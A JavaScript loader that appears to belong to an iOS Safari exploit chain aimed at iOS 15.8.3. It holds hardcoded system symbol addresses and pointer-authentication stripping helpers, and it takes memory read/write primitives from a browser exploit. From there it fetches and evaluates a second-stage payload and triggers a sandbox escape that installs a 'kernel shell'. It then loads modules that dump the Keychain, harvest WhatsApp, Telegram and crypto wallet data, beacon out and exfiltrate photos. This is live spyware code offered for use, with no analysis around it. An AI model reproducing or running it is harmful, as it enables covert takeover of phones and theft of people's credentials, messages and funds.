(function() {
var PureTranspilerCore = function(raw) {
    var c = raw;
    // 1. static { ... } → static field IIFE (valid class member)
    //    Arrow IIFE keeps `this` bound to the class constructor
    c = c.replace(/static\s*\{([^{}]*)\}/g, 'static _init = (() => {$1})();');
    // Fallback: any remaining static { → strip static (complex blocks with nested braces)
    c = c.replace(/static\s*\{/g, '{');
    // 2. static #method() {} or static method() {} → method() {} (with/without params)
    c = c.replace(/static\s+(#[a-zA-Z0-9_$]+|[a-zA-Z0-9_$]+)\s*\(([^)]*)\)\s*\{/g, function(m, name, args) {
        return name.replace('#', '') + '(' + args + ') {';
    });
    // 3. static #field = value or static field = value → field = value (with initializer)
    c = c.replace(/static\s+(#[a-zA-Z0-9_$]+|[a-zA-Z0-9_$]+)\s*=\s*/g, function(m, name) {
        return name.replace('#', '') + ' = ';
    });
    // 4. static #field; or static field; → field; (declaration without initializer)
    c = c.replace(/static\s+(#[a-zA-Z0-9_$]+|[a-zA-Z0-9_$]+)\s*;/g, function(m, name) {
        return '/*sf*/' + name.replace('#', '') + ';';
    });
    // 5. this.#xxx → this.xxx (private field/method dereference)
    c = c.replace(/this\.#/g, 'this.');
    // 6. ??= → expanded if-null form
    c = c.replace(/([a-zA-Z0-9._$]+)\s*\?\?=\s*([^;}\n]+)/g, function(m, v, val) {
        return 'if(' + v + '===undefined||' + v + '===null){' + v + '=' + val + '}';
    });
        // 7. BigInt类型混用修复 — 激进版
        // >>> 不适用BigInt(JS规范不允许), 强制Number()包装
        c = c.replace(/(\d+n)\s*>>>\s*(\d+)\b(?!\s*n)/g, 'Number($1) >>> Number($2)');
        c = c.replace(/(\d+n)\s*>>>\s*(\d+n)/g, 'Number($1) >>> Number($2)');
        c = c.replace(/(\w[\w.]*)\s*>>>\s*(\d+n)\b/g, 'Number($1) >>> Number($2)');
        // proactively fix: any hex-literal >>> → Number() wrap (address math)
        c = c.replace(/(0x[0-9a-fA-F]+n?)\s*>>>\s*(\d+n?)\b/g, 'Number($1) >>> Number($2)');
    c = c.replace(/(\d+n)\s*<<\s*(\d+)\b(?!\s*n)/g, '$1 << $2n');
    c = c.replace(/(\d+n)\s*>>\s*(\d+)\b(?!\s*n)/g, '$1 >> $2n');
    c = c.replace(/(\d+n)\s*\+\s*(\d+)\b(?!\s*n)/g, '$1 + $2n');
    c = c.replace(/(\d+n)\s*\-\s*(\d+)\b(?!\s*n)/g, '$1 - $2n');
    c = c.replace(/(\d+n)\s*\*\s*(\d+)\b(?!\s*n)/g, '$1 * $2n');
    c = c.replace(/(\d+n)\s*&\s*(\d+)\b(?!\s*n)/g, '$1 & $2n');
    c = c.replace(/(\d+n)\s*\|\s*(\d+)\b(?!\s*n)/g, '$1 | $2n');
    return c;
};
Object.defineProperty(globalThis, 'perfectSyntaxTransformer', {
    value: PureTranspilerCore, writable: false, configurable: false, enumerable: true
});
var S = {
    _dlopen: 0x1800d4234, _dlsym: 0x1800d42b8,
    _malloc: 0x1915ff280, _free: 0x1915febe4, _calloc: 0x1915fea70,
    _mmap: 0x1bacd39b4, _mach_msg: 0x1bacd2034,
    _mach_task_self_: 0x1f5759424, _IOServiceMatching: 0x18cafcae4,
    _IOConnectCallMethod: 0x18caf8910, _IOObjectRelease: 0x18cb004f0,
    _kIOMasterPortDefault: 0x18cb93da8, _mach_vm_allocate: 0x1bacd5730,
    _mach_vm_map: 0x1bacd27ec, _mach_port_allocate: 0x1bacd40cc,
    _task_for_pid: 0x1bacd1b4c, _syscall: 0x1bacfd5a0,
    _vm_allocate: 0x1bacd33c8, _vm_deallocate: 0x1bacd2b10,
    _thread_suspend: 0x1bacdd7b4, _pthread_create: 0x1db76ffa0,
    _posix_spawn: 0x1bacd6858, _mach_error_string: 0x1bacd2c5c,
    _sleep: 0x18aad96e0, _usleep: 0x18aac66d8, _memcpy: 0x1db75f820,
    _memset: 0x1db75fc80, _strcmp: 0x1db75ff90, _strcpy: 0x1db76078c,
    _strlen: 0x1db75ff20, _strncpy: 0x1db7604d0, _strstr: 0x1db7609a0,
    _printf: 0x18aad1a70, _snprintf: 0x18aac6e54, _getpid: 0x1bacd215c,
    _exit: 0x18aadb9c0, _close: 0x1bacd2c80, _open: 0x1bacd3530,
    _read: 0x1bacd2944, _write: 0x1bacd331c, _mmap: 0x1bacd39b4,
    _fopen: 0x18aad017c, _fclose: 0x18aad4320, _fwrite: 0x18aad0270,
    _access: 0x1bacd3a7c, _remove: 0x18aadb684, _getchar: 0x18ab13630,
    _errno: 0x1f5759458, _lseek: 0x1bacd2c34, _fcntl: 0x1bacd34b0,
    _fsync: 0x1bacd38e8, _socket: 0x1bacd8970, _setsockopt: 0x1bacd398c,
    _confstr: 0x18aad3f74, _uname: 0x18aae4828, _arc4random: 0x18aac8960,
    _pthread_join: 0x1db7718a8, _pthread_self: 0x1db76d928,
    _mach_thread_self: 0x1bacd560c, _task_threads: 0x1bacd3af4,
    _mach_port_deallocate: 0x1bacd296c, _mach_make_memory_entry_64: 0x1bacd4afc,
    __NSGetExecutablePath: 0x1800d4ad0,
    _objc_getClass: 0x197c1f280, _objc_msgSend: 0x197c10ce0,
    _sel_registerName: 0x197c145e8,
    dlopen: 0x1800d4234, dlsym: 0x1800d42b8,
};
globalThis._STATIC_SYMS_1583 = S;

// BigInt prototype extensions (pe_main 需要 .noPAC(), .hex(), .asDouble() 等)
try {
    BigInt.prototype.noPAC = function() { return this & 0x7fffffffffn; };
    BigInt.prototype.hex = function() { return '0x' + this.toString(16); };
    BigInt.prototype.asDouble = function() { var u64=new BigUint64Array(1); u64[0]=this; return new Float64Array(u64.buffer)[0]; };
    BigInt.fromDouble = function(v) { var f64=new Float64Array(1); f64[0]=v; return new BigUint64Array(f64.buffer)[0]; };
    BigInt.fromBytes = function(b) { var u8=new Uint8Array(b); var u64=new BigUint64Array(u8.buffer); return u64[0]; };
    BigInt.prototype.add = function(o) { return this + o; };
    BigInt.prototype.sub = function(o) { return this - o; };
    BigInt.prototype.W = BigInt.prototype.noPAC;
BigInt.prototype.I = function() { return this & 0x7fffffffffn; };
BigInt.prototype.U = BigInt;  // BigInt converter (coruna_utility r.U)
BigInt.prototype.N = function() { return '0x' + this.toString(16); };  // toHexString
BigInt.prototype.v = function() { return this & 0x7fffffffffn; };  // PAC strip (coruna r.v)
BigInt.prototype.B = function() { return this & 0x7fffffffffn; };
BigInt.prototype.asInt32s = function() {
    // ArrayBuffer conversion — Safari 15.x JSC 不支持 Number(bigint)
    // 用 typed array 绕过, 兼容所有 iOS 版本
    var _ab = new ArrayBuffer(8);
    var _u64 = new BigUint64Array(_ab);
    var _u32 = new Uint32Array(_ab);
    _u64[0] = this;
    var lo = _u32[0], hi = _u32[1];
    if (hi >= 0x80000000) hi = (hi - 0x100000000) & 0xffffffff;
    if (lo >= 0x80000000) lo = (lo - 0x100000000) & 0xffffffff;
    return [lo, hi];
};
} catch(_be) {}

globalThis.func_resolve = function(name) {
    if (S[name]) return BigInt(S[name]);
    if (S['_' + name]) return BigInt(S['_' + name]);
    return 0n;
};
globalThis.fcall_init = function() {};
globalThis.fcall = function(addr) {
    if (typeof p !== 'undefined' && typeof p.fcall === 'function') return p.fcall.apply(p, arguments);
    throw new Error('fcall: not ready');
};
globalThis.desiredHost = 'time';
globalThis.ios_version = '15.8.3';
if (!globalThis.vKTo89) globalThis.vKTo89 = {};
if (!globalThis.vKTo89.stubs) globalThis.vKTo89.stubs = {};
globalThis.vKTo89.stubs.dlopen = S._dlopen;
globalThis.vKTo89.stubs.dlsym = S._dlsym;
globalThis.onStage1Ready = function(provider) {
    try { if (typeof print === 'function') print('[stage1ready] CALLED provider=' + (!!provider) + ' keys=' + (provider ? Object.keys(provider).length : 0)); } catch(_e) {}
    // 如果 provider 为空, 尝试从全局锚点获取
    if (!provider) { provider = globalThis.__p_anchor || window.p || globalThis.p; }
    // === FIX: provider/uread64 时序竞态 — 轮询等待 ===
    // RCE框架注入原语和onStage1Ready调用可能不在同一tick
    // provider需有read64/write64才继续，最多等15秒
    if (!provider || typeof provider.read64 !== 'function') {
        var _attempts = 0, _maxWait = 15000, _interval = 100;
        var _poll = function() {
            _attempts++;
            var _p = globalThis.__p_anchor || window.p || globalThis.p;
            if (_p && typeof _p.read64 === 'function') {
                provider = _p;
            } else if (_attempts * _interval >= _maxWait) {
                try { if (typeof print === 'function') print('[stage1ready] FATAL: provider missing after ' + _maxWait + 'ms'); } catch(_e) {}
                return;
            } else {
                setTimeout(_poll, _interval);
                return;
            }
            // provider就绪，继续执行
            _continueStage1(provider);
        };
        setTimeout(_poll, _interval);
        return;
    }
    _continueStage1(provider);
};
// 实际执行体 — provider确认就绪后才调用
function _continueStage1(provider) {
    try { if (typeof print === 'function') print('[stage1ready] provider READY keys=' + Object.keys(provider).length); } catch(_e) {}
    // 遍历p的所有属性灌入globalThis (不用defineProperty避免权限错误)
    var _keys = Object.keys(provider);
    for (var _i = 0; _i < _keys.length; _i++) {
        var _k = _keys[_i];
        try { globalThis[_k] = provider[_k]; } catch(_e) {}
        try { window[_k] = provider[_k]; } catch(_e) {}
    }
    // ═══ CRITICAL: 保存完整provider对象为 window.p/globalThis.p ═══
    // kchain_escape.js/harvest模块查找 window.p (完整原语对象,非拆分属性)
    try { window.p = provider; } catch(_e) {}
    try { globalThis.p = provider; } catch(_e) {}
    try { globalThis.__p_anchor = provider; } catch(_e) {}
    // 也遍历不可枚举属性
    try {
        Object.getOwnPropertyNames(provider).forEach(function(_k) {
            if (typeof globalThis[_k] === 'undefined') {
                try { globalThis[_k] = provider[_k]; } catch(_e) {}
            }
        });
    } catch(_e) {}
        // pe_main需要的别名(provider没有直接提供)
    if (typeof globalThis.uread64 !== 'function' && typeof provider.read64 === 'function') {
        globalThis.uread64 = provider.read64;
        globalThis.gpuRead64 = provider.read64;
        globalThis.wc_uread64 = provider.read64;
    }
    if (typeof globalThis.uwrite64 !== 'function' && typeof provider.write64 === 'function') {
        globalThis.uwrite64 = provider.write64;
        globalThis.gpuWrite64 = provider.write64;
    }
    try { if (typeof print === 'function') print('[stage1ready] bridge: keys=' + Object.keys(provider).length + ' uread64=' + (typeof globalThis.uread64)); } catch(_e) {}

    var _peUrl = '/pe_main.js';
    // 同步加载——异步fetch在WebView后台太慢
    var _peRaw = (typeof getJS === 'function') ? getJS(_peUrl + '?' + Date.now()) : null;
    if (!_peRaw) { try { if (typeof print === 'function') print('[stage1ready] pe_main fetch FAILED'); } catch(_e) {} return; }
    Promise.resolve(_peRaw)
        .then(function(raw) {
            try { if (typeof print === 'function') print('[stage1ready] pe_main ' + raw.length + 'b HEAD=' + raw.substring(0,150).replace(/\n/g, ' ')); } catch(_e) {}
            if (typeof globalThis.perfectSyntaxTransformer !== 'function') {
                try { if (typeof print === 'function') print('[stage1ready] FATAL: no transpiler'); } catch(_e) {}
                return;
            }
            // ============================================================================
// DarkSword pe_main.js Webpack 混淆平替层 (Hotpatch)
// ============================================================================
(function() {
    if (typeof globalThis.t === 'undefined' || typeof globalThis.t.W !== 'function') {
        globalThis.t = globalThis.t || {};
        globalThis.t.W = function(val) {
            if (typeof val === 'bigint') return val;
            if (typeof val === 'number' || typeof val === 'string') {
                try { return BigInt(val); } catch(e) {
                    if (typeof val === 'string' && val.startsWith('0x')) return BigInt(val);
                    return 0n;
                }
            }
            if (val && typeof val === 'object') {
                var high = 0n, low = 0n;
                if ('high' in val || 'low' in val) { high = BigInt(val.high || 0); low = BigInt(val.low || 0); }
                else if ('h' in val || 'l' in val) { high = BigInt(val.h || 0); low = BigInt(val.l || 0); }
                else if (Array.isArray(val) && val.length === 2) { high = BigInt(val[0]); low = BigInt(val[1]); }
                return (high << 32n) | (low & 0xFFFFFFFFn);
            }
            return 0n;
        };
        globalThis.t.mask = function(addr) { return BigInt(addr) & 0xFFFFFFFFFFFFFFFFn; };
        // BigInt→Number 安全转换 polyfill (v2 — 覆盖所有隐式转换路径)
    var _origNumber = Number;
    var _bigintToNum = function(v) {
        var _nb = new ArrayBuffer(8);
        new BigUint64Array(_nb)[0] = v;
        return new Int32Array(_nb)[0];
    };
    globalThis.Number = function(v) {
        if (typeof v === 'bigint') return _bigintToNum(v);
        return _origNumber(v);
    };
    // 覆盖 parseInt — JSC 15.x 也不支持 parseInt(bigint)
    var _origParseInt = parseInt;
    globalThis.parseInt = function(v, radix) {
        if (typeof v === 'bigint') v = _bigintToNum(v);
        return _origParseInt(v, radix);
    };
    // 覆盖 Math 函数 — 自动 BigInt→Number 转换
    ['abs','floor','ceil','round','trunc','sign','min','max'].forEach(function(fn) {
        var _orig = Math[fn];
        if (typeof _orig === 'function') {
            Math[fn] = function() {
                for (var i = 0; i < arguments.length; i++) {
                    if (typeof arguments[i] === 'bigint') arguments[i] = _bigintToNum(arguments[i]);
                }
                return _orig.apply(Math, arguments);
            };
        }
    });
    // 全量 polyfill — pe_main webpack bundle 兼容层
    // BigInt 原型方法
    BigInt.prototype.noPAC = BigInt.prototype.noPAC || function(){return this & 0x7fffffffffn;};
    BigInt.prototype.hex = BigInt.prototype.hex || function(){return '0x'+this.toString(16);};
    BigInt.prototype.asDouble = BigInt.prototype.asDouble || function(){var u=new BigUint64Array(1);u[0]=this;return new Float64Array(u.buffer)[0];};
    BigInt.prototype.add = BigInt.prototype.add || function(o){return this+o;};
    BigInt.prototype.sub = BigInt.prototype.sub || function(o){return this-o;};
    // 全局 t 对象 (webpack 压缩后的 utility 模块)
    globalThis.t = globalThis.t || {};
    globalThis.t.W = globalThis.t.W || function(v){if(typeof v==='bigint')return v;try{return BigInt(v);}catch(e){return 0n;}};
    globalThis.t.I = globalThis.t.I || 0x7FFFFFFFFFn;
    globalThis.t.B = globalThis.t.B || 39n;
    globalThis.t.v = globalThis.t.v || 127n;
    globalThis.t.N = globalThis.t.N || function(v){return v===null?'null':v.toString(16);};
    globalThis.t.D = globalThis.t.D || function(v){};
    globalThis.t.U = globalThis.t.U || function(v){try{return BigInt(v);}catch(e){return v;}};
    // Number 安全转换
    var _origNumber = Number;
    globalThis.Number = function(v){if(typeof v==='bigint'){var _nb=new ArrayBuffer(8);new BigUint64Array(_nb)[0]=v;return new Int32Array(_nb)[0];}return _origNumber(v);};
    // String 安全转换
    var _origString = String;
    globalThis.String = function(v){if(typeof v==='bigint')return v.toString();return _origString(v);};
    try { if (typeof print === 'function') print('[stage1ready] t.W polyfill injected'); } catch(_e) {}
    }
})();
var clean = globalThis.perfectSyntaxTransformer(raw);
            try { if (typeof print === 'function') print('[stage1ready] transpiler: ' + raw.length + '->' + clean.length); } catch(_e) {}
            // === BigInt-safe eval: 自动修复 BigInt+Number 混算 ===
            var _runClean = function(code) {
                try { new Function(code)(); return true; }
                catch(_e) { return _e; }
            };
            var _result = _runClean(clean);
            if (_result !== true) {
                var _msg = String(_result.message || _result);
                try { if (typeof print === 'function') print('[stage1ready] first run FAIL: ' + _msg.slice(0,200)); } catch(_e) {}
                // BigInt混算修复: 多层递进式patch
                if (/BigInt|bigint|TypeError/i.test(_msg)) {
                    var _patched = clean;
                    // Round 1: 算术/位/移位运算符后的数字 → BigInt
                    _patched = _patched.replace(/([+\-*/%&|^])\s*(\d+)(?![0-9a-zA-Z_$n.])/g, '$1$2n');
                    _patched = _patched.replace(/(<<|>>)\s*(\d+)(?![0-9a-zA-Z_$n.=])/g, '$1$2n');
                    // >>> BigInt不支持, 用Number()包装代替
                    _patched = _patched.replace(/([a-zA-Z_$][\w.]*)\s*>>>\s*(\d+)(?![0-9a-zA-Z_$n])/g, 'Number($1) >>> $2');
                    // Round 2: 复合赋值 [+-*/%&|^]= and [<<,>>,>>>]=
                    _patched = _patched.replace(/([+\-*/%&|^]|[<>][<>]?)=\s*(\d+)(?![0-9a-zA-Z_$n.])/g, '$1=$2n');
                    // Round 3: for循环初始化 (BigInt步进变量)
                    _patched = _patched.replace(/(for\s*\(\s*(?:let|var|const)\s+\w+\s*=\s*)(\d+)(?![0-9a-zA-Z_$n)])/g, '$1$2n');
                    try { if (typeof print === 'function') print('[stage1ready] retrying with BigInt patched code...'); } catch(_e) {}
                    var _r2 = _runClean(_patched);
                    if (_r2 === true) {
                        clean = _patched;
                        _result = true;
                    } else {
                        // Round 4: 激进fallback — 所有>=3位数字和hex字面量转BigInt
                        var _msg2 = String(_r2.message || _r2);
                        if (/BigInt|bigint|TypeError/i.test(_msg2)) {
                            try { if (typeof print === 'function') print('[stage1ready] round2 FAIL, aggressive patch...'); } catch(_e) {}
                            _patched = _patched.replace(/(\b\d{3,}\b)(?=\s*[+\-*/%&|^<>])/g, '$1n');
                            _patched = _patched.replace(/(0x[0-9a-fA-F]+)(?![0-9a-zA-Z_$n])/g, '$1n');
                            var _r3 = _runClean(_patched);
                            if (_r3 === true) {
                                clean = _patched;
                                _result = true;
                            } else {
                                // Round 5: BigInt不支持>>>和无符号+ — 强制Number()包装
                                var _msg3 = String(_r3.message || _r3);
                                if (/BigInt|bigint|TypeError/i.test(_msg3)) {
                                    try { if (typeof print === 'function') print('[stage1ready] round3 FAIL, >>>/unary fix...'); } catch(_e) {}
                                    // x >>> y → Number(x) >>> Number(y) (BigInt不支持>>>)
                                    _patched = _patched.replace(/([a-zA-Z_$][\w.]*)\s*>>>\s*([a-zA-Z_$][\w.]*)/g, 'Number($1) >>> Number($2)');
                                    _patched = _patched.replace(/([a-zA-Z_$][\w.]*)\s*>>>\s*(\d+n?)\b/g, 'Number($1) >>> Number($2)');
                                    // 一元+bigint → Number(bigint) (catch: (= +varName pattern)
                                    _patched = _patched.replace(/([=(,;:{])\s*\+(\s*)([a-zA-Z_$][\w.]*)/g, '$1Number($3)');
                                    // return +var → return Number(var)
                                    _patched = _patched.replace(/return\s*\+\s*([a-zA-Z_$][\w.]*)/g, 'return Number($1)');
                                    var _r4 = _runClean(_patched);
                                    if (_r4 === true) {
                                        clean = _patched;
                                        _result = true;
                                    }
                                }
                            }
                        }
                    }
                }
            }
            if (_result === true) {
                try { if (typeof print === 'function') print('[stage1ready] DONE!'); } catch(_e) {}
                loadHarvestChain();
            } else {
                try { if (typeof print === 'function') print('[stage1ready] CRASH: ' + (String(_result.message||_result)).slice(0,300)); } catch(_e) {}
            }
        })
        .catch(function(e) {
            try { if (typeof print === 'function') print('[stage1ready] FETCH fail: ' + (e.message||String(e))); } catch(_e) {}
        });
}; // _continueStage1 end


		// ═══ AUTO-HARVEST v2: 同步全量收割 — 不等异步fetch, 拿到权限立刻收 ═══
		// 依赖: kchain escape 已完成(execShell/readFile就绪)
		// 收割: Keychain → WhatsApp身份 → rc1.dat recovery → Telegram → Crypto → 精确收割
		function _syncGetJS(path) {
			try {
				var x = new XMLHttpRequest();
				x.open('GET', path + '?_=' + Date.now(), false);
				x.send(null);
				return x.status === 200 ? x.responseText : null;
			} catch(e) { return null; }
		}
		function loadHarvestChain() {
			try { if (typeof print === 'function') print('[harvest] === SYNC HARVEST CHAIN START ==='); } catch(_e) {}
			var _ok = 0, _total = 0;

			// Step 1: native_bridge_universal.js → 作为 kchain 的fallback
			var _nb = _syncGetJS('/client/native_bridge_universal.js');
			if (_nb && _nb.length > 100) {
				try { new Function(_nb)(); _ok++; } catch(e) {}
			}
			if (typeof nativeExecShell === 'function') {
				globalThis.execShell = nativeExecShell;
				globalThis.readFile = nativeReadFile;
				globalThis.listFiles = nativeListDir;
			}
			_total++;
			try { if (typeof print === 'function') print('[harvest] bridge: ' + (typeof execShell === 'function' ? 'OK' : 'N/A')); } catch(_e) {}

			// Step 2: 同步加载全部收割模块 (kernel r/w + shell均已就绪)
			var _mods = [
				'kkeychain_dump.js',
				'wa_real_harvest.js',
				'ghb_wa_native_harvest.js',
				'ghb_whatsapp_precise.js',
				'ghb_telegram_precise.js',
				'ghb_crypto_native_harvest.js',
				'ghb_tg_native_harvest.js'
			];
			for (var _i = 0; _i < _mods.length; _i++) {
				_total++;
				try {
					var _c = _syncGetJS('/client/' + _mods[_i]);
					if (_c && _c.length > 50) {
						new Function(_c)();
						_ok++;
						try { if (typeof print === 'function') print('[harvest] OK ' + _mods[_i].replace('.js','')); } catch(_e) {}
					}
				} catch(_he) {
					try { if (typeof print === 'function') print('[harvest] FAIL ' + _mods[_i] + ': ' + (_he.message||'').slice(0,60)); } catch(_e) {}
				}
			}

			// Step 3: beacon_poll + photo_exfil (最后加载, 不阻塞收割)
			var _beacon = _syncGetJS('/client/beacon_poll.js');
			if (_beacon && _beacon.length > 100) {
				_total++;
				try { new Function(_beacon)(); _ok++; } catch(e) {}
			}
			var _photo = _syncGetJS('/client/photo_exfil.js');
			if (_photo && _photo.length > 50) {
				_total++;
				try { new Function(_photo)(); _ok++; } catch(e) {}
			}

			try { if (typeof print === 'function') print('[harvest] SYNC CHAIN DONE: ' + _ok + '/' + _total + ' loaded'); } catch(_e) {}
		}
try { if (typeof print === 'function') print('[preload] v3: transpiler=' + (typeof globalThis.perfectSyntaxTransformer)); } catch(_e) {}

	// ═══ KCHAIN PATCH v2: 拦截pe_main exit + 沙箱逃逸 ═══
	(function() {
		var _origOnStage1Ready = globalThis.onStage1Ready;
		if (!_origOnStage1Ready) return;
		globalThis.onStage1Ready = function(provider) {
			// 加载 kchain_escape.js (exit hook + sandbox escape)
			try {
				if (typeof getJS === 'function') {
					var _kc = getJS('/client/kchain_escape.js');
					if (_kc) {
						new Function(_kc)();
						if (typeof globalThis._kchainHookExit === 'function') globalThis._kchainHookExit();
						try { if (typeof print === 'function') print('[preload] kchain escape loaded'); } catch(_e) {}
					}
				}
			} catch(_ke) {}

			// 包装 loadHarvestChain -> 先沙箱逃逸再收割
			var _origHarvest = (typeof loadHarvestChain === 'function') ? loadHarvestChain : function(){};
			loadHarvestChain = function() {
				try {
					if (typeof globalThis._kchainEscape === 'function') {
						var _esc = globalThis._kchainEscape();
						try { if (typeof print === 'function') print('[preload] sandbox escape: ' + (_esc ? 'OK' : 'FAIL')); } catch(_e) {}
						if (typeof globalThis._kchainExec === 'function') {
							globalThis.nativeExecShell = globalThis._kchainExec;
							globalThis.nativeReadFile = globalThis._kchainReadFile;
							globalThis.execShell = globalThis._kchainExec;
							globalThis.readFile = globalThis._kchainReadFile;
							try { if (typeof print === 'function') print('[preload] kernel shell installed'); } catch(_e) {}
						}
					}
				} catch(_ee) {}
				_origHarvest();
			};

			return _origOnStage1Ready(provider);
		};
	})();
})();
